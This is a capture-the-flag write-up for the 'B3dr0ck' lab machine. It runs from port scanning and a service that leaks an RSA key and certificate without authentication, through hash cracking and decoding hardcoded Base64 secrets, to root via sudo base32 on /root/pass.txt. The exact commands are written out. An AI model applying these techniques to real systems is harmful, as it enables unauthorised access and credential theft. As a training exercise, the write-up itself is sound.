### 1. Enumeration

#### Port scan

I initiated a port scan to enumerate open ports, discover exposed services, and identify potential attack vectors.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d.png" style="max-width:100%; border-radius:8px;">

Initial reconnaissance using **Scapot** revealed three open ports: `80/HTTP`, `22/SSH`, and `4040`. To further enumerate these services, Nmap NSE scripts were executed to conduct a more in-depth analysis.

```
PORT     STATE SERVICE      VERSION
22/tcp   open  ssh          OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http         nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to https://10.66.173.4:4040/
4040/tcp open  ssl/yo-main?
| ssl-cert: Subject: commonName=localhost
```

The HTTP service on port 4040 exposes an "ABC — Abbadabba Broadcasting Company" page that leaks internal notes from a user named *Barney*:

```
Hey, it's Barney. I only figured out nginx so far, what the h3ll is a database?!?
Bamm Bamm tried to setup a sql database, but I don't see it running.
Looks like it started something else, but I'm not sure how to turn it off...
said it was from the toilet and OVER 9000!
```

#### Web enumeration

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d2.png" style="max-width:100%; border-radius:8px;">

The web application reveals valuable reconnaissance data. It indicates the system is under development and exposes internal notes from Barney. We can infer the server is running **Nginx**, while an SQL database was unsuccessfully configured. The reference to "OVER 9000" hints at a high-numbered port in use.

Based on this, a targeted port scan was performed on the range 9000–65535. This revealed that port `9009` and `54321` are open.

```
sudo nmap -Pn -n -p9000-65535 -sV --min-rate 5000 -sS 10.66.173.4 -vvv

PORT      STATE SERVICE     VERSION
9009/tcp  open  pichat?
54321/tcp open  ssl/unknown
```

### 2. Exploitation

Further interaction with the service on port `9009` revealed that it functions as an insecure certificate recovery mechanism. By supplying specific keywords such as `key` or `certificates`, the service discloses the corresponding **RSA private key** and **client certificate** — without any authentication.

```
nc 10.66.173.4 9009

What are you looking for? key
Sounds like you forgot your private key. Let's find it for you...
-----BEGIN RSA PRIVATE KEY-----
... (private key disclosed) ...
-----END RSA PRIVATE KEY-----
```

```
What are you looking for? certificates
Sounds like you forgot your certificate. Let's find it for you...
-----BEGIN CERTIFICATE-----
... (client certificate for "Barney Rubble" disclosed) ...
-----END CERTIFICATE-----
```

The ability to obtain both the certificate and its associated private key effectively compromises any service relying on this trust model, allowing a full authentication bypass.

Using the obtained certificate and private key, mutual TLS authentication was performed against the service on port `54321`:

```
openssl s_client -connect 10.66.173.4:54321 -cert certificate -key client.key
```

This granted access to a restricted interactive interface (`b3dr0ck>`). The `help` command discloses a password hint in the form of an MD5 hash associated with the user **Barney Rubble**:

```
d1ad7c0a3805955a35eb260dab4180dd
```

Cracking the hash gives Barney's password, which we use to get a shell as **barney**.

### 3. Post-Exploitation

#### Lateral movement to fred

After obtaining a shell as **barney**, a `sudo -l` check shows the user can run `/usr/bin/certutil` as root:

```
(ALL : ALL) /usr/bin/certutil
```

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d3.png" style="max-width:100%; border-radius:8px;">

Further analysis of the `certutil` binary revealed it attempts to read a protected file. When executed as a low-privileged user it fails (`EACCES`), but since it can be run with `sudo` it can access the protected cryptographic material.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d4.png" style="max-width:100%; border-radius:8px;">

Reviewing the application source at `/usr/share/abc/dist/server.js` revealed a critical function performing **double Base64 decoding**:

```
var dd = function(s){
  return Buffer.from(Buffer.from(s,"base64").toString(),"base64").toString()
};
```

Two encoded secrets were identified:

```
var FRED_SEC = dd("V1dGaVltRkVZV0ppWVVRd01EQXdJUW89Cg==");
var BARNEY_SEC = dd("WkRGaFpEZGpNR0V6T0RBMU9UVTFZVE0xWldJeU5qQmtZV0kwTVRnd1pHUT0=");
```

Decoding Fred's value gives his password:

```
echo "V1dGaVltRkVZV0ppWVVRd01EQXdJUW89Cg==" | base64 -d | base64 -d
```

This grants access as **fred**.

#### Escalation to root

Running `sudo -l` as **fred** reveals:

```
User fred may run the following commands on ip-10-66-173-4:
    (ALL : ALL) NOPASSWD: /usr/bin/base32 /root/pass.txt
    (ALL : ALL) NOPASSWD: /usr/bin/base64 /root/pass.txt
```

Both utilities can read the root-owned file `/root/pass.txt`. Leveraging this, the file was read using `base32`:

```
sudo /usr/bin/base32 /root/pass.txt
```

The output was encoded multiple times. By performing sequential decoding (Base32 → Base32 → Base64), the original value was recovered:

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d5.png" style="max-width:100%; border-radius:8px;">

The recovered hash was submitted to CrackStation, which revealed the plaintext password for the **root** user, ultimately allowing full system compromise and completing the B3dr0ck machine.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d6.png" style="max-width:100%; border-radius:8px;">
